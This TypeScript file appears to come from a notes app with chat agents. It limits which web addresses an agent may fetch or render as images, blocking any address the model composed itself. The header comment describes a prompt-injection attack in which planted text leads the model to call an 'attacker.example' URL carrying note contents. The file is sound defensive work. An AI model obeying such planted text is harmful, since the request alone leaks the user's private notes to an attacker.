/**
 * Which web addresses an assistant may open, or draw as a picture.
 *
 * The chat agents read private notes and also text written by strangers: a
 * clipped page, an imported chat, a search result. Planted text there can ask
 * the model to call `https://attacker.example/?d=<something from a note>`. The
 * request itself is the leak, so telling the model not to is not enough: a page
 * reader does it at once, and a picture in a saved note does it when the note
 * is opened.
 *
 * The rule: an address must already have stood, whole, in something the agent
 * was given (the user's words, the open note, a tool result). An address the
 * model put together itself is refused, so nothing can be written into it.
 *
 * No Deno APIs, so the Node test runner can import this directly.
 */

const BREAKS = /[\s<>"'`|\\[\]]+/;
const TRAILING = /[).,;:!?*_}\u2026\u201c\u201d\u2019]$/;

/** One spelling per address: scheme, "www.", fragment and last slash do not count. */
export function normalizeAddress(raw: string): string | null {
  const text = raw.trim().replace(/&amp;/gi, "&");
  if (!text) return null;
  try {
    const url = new URL(/^[a-z][a-z0-9+.-]*:/i.test(text) ? text : `https://${text.replace(/^\/\//, "")}`);
    if (url.protocol !== "https:" && url.protocol !== "http:") return null;
    const login = url.username || url.password ? `${url.username}:${url.password}@` : "";
    const path = url.search ? url.pathname : url.pathname.replace(/\/+$/, "");
    return `${login}${url.host.replace(/^www\./, "")}${path}${url.search}`;
  } catch {
    return null;
  }
}

/** Every address written in a text, with and without the punctuation after it. */
export function addressesIn(text: string): Set<string> {
  const found = new Set<string>();
  for (const word of text.split(BREAKS)) {
    if (!word.includes(".")) continue;
    const scheme = word.search(/https?:\/\//i);
    let candidate = scheme >= 0 ? word.slice(scheme) : word.replace(/^[(*_]+/, "");
    for (;;) {
      const address = normalizeAddress(candidate);
      if (address) found.add(address);
      if (!TRAILING.test(candidate)) break;
      candidate = candidate.slice(0, -1);
    }
  }
  return found;
}

export interface KnownAddresses {
  /** Text the agent was given: addresses in it may be opened. */
  learn(text: string): void;
  /**
   * Text the model wrote (a tool's arguments). An address that first appears
   * here stays closed, even when a later search returns the note it was put in.
   */
  distrust(text: string): void;
  has(address: unknown): boolean;
}

export function createKnownAddresses(given: string[] = []): KnownAddresses {
  // Read only when somebody asks: most turns open no address at all.
  let unread = [...given];
  const known = new Set<string>();
  const composed = new Set<string>();
  const read = () => {
    for (const text of unread) {
      for (const address of addressesIn(text)) if (!composed.has(address)) known.add(address);
    }
    unread = [];
  };
  return {
    learn(text) {
      if (text) unread.push(text);
    },
    distrust(text) {
      const written = addressesIn(text);
      if (written.size === 0) return;
      read();
      for (const address of written) if (!known.has(address)) composed.add(address);
    },
    has(address) {
      const wanted = normalizeAddress(String(address ?? ""));
      if (!wanted) return false;
      read();
      return known.has(wanted);
    },
  };
}

/** What a tool answers when the model asks for an address nobody gave it. */
export function unknownAddressResult(url: string): string {
  return JSON.stringify({
    error: "unknown_address",
    url,
    message:
      "Only an address that the user wrote, or that stands in the open note or in a result from this turn, can be opened. Nothing was fetched. Find the page with web_search, or ask the user to paste the link.",
  });
}

const MEDIA_TAG = /<(?=(?:img|image|picture|source|video|audio|track|iframe|embed|object|link|input|svg|style)\b)/gi;
/** The one shape of such a tag that is easy to judge; every other shape is shown as text. */
const PLAIN_TAG = /^<[a-z]+((?:\s+[a-z-]+(?:="[^"<>]*")?)*)\s*\/?>/i;
const ADDRESS_ATTRIBUTE = /\s(?:src|srcset|href|poster|data|style)="([^"]*)"/gi;

/** The user's own file or a place inside the app: nothing leaves for a strange server. */
function isOwnPath(address: string): boolean {
  return !/[:&\\]/.test(address) && !address.startsWith("//");
}

/**
 * Text the model wrote for a note or a page, without pictures or players from
 * an address nobody gave it. A picture becomes a plain link, so the reader still
 * sees what was meant and nothing is requested until somebody clicks.
 */
export function withoutStrangeMedia(markdown: string, addresses: Pick<KnownAddresses, "has">): string {
  const allowed = (address: string) => isOwnPath(address) || addresses.has(address);
  const definesAddress = /^ {0,3}\[[^\]]+\]:\s*\S/m.test(markdown);
  return markdown
    .replace(MEDIA_TAG, (mark, at: number, whole: string) => {
      const attributes = PLAIN_TAG.exec(whole.slice(at, at + 4000))?.[1];
      if (attributes === undefined) return "&lt;";
      for (const [, address] of attributes.matchAll(ADDRESS_ATTRIBUTE)) if (!allowed(address)) return "&lt;";
      return mark;
    })
    // `![[file.png]]` is the user's own attachment and stays.
    .replace(/!(?=\[(?!\[))/g, (mark, at: number, whole: string) => {
      const rest = whole.slice(at, at + 4000);
      const target = /^!\[[^[\]\\]*\]\(\s*<?([^\s)>]*)/.exec(rest)?.[1];
      if (target !== undefined) return allowed(target) ? mark : "";
      // Brackets inside the label, or an address defined further down: too
      // clever to judge, so it becomes a link when an address is near.
      return definesAddress || /\]\s*\(/.test(rest.split("\n\n")[0]) ? "" : mark;
    });
}

/** Arguments of a tool that writes note text, with that text made safe to draw. */
export function withSafeNoteText(
  args: Record<string, unknown>,
  addresses: Pick<KnownAddresses, "has">,
): Record<string, unknown> {
  const safe = { ...args };
  for (const key of ["content", "text", "replace"]) {
    if (typeof safe[key] === "string") safe[key] = withoutStrangeMedia(safe[key] as string, addresses);
  }
  return safe;
}
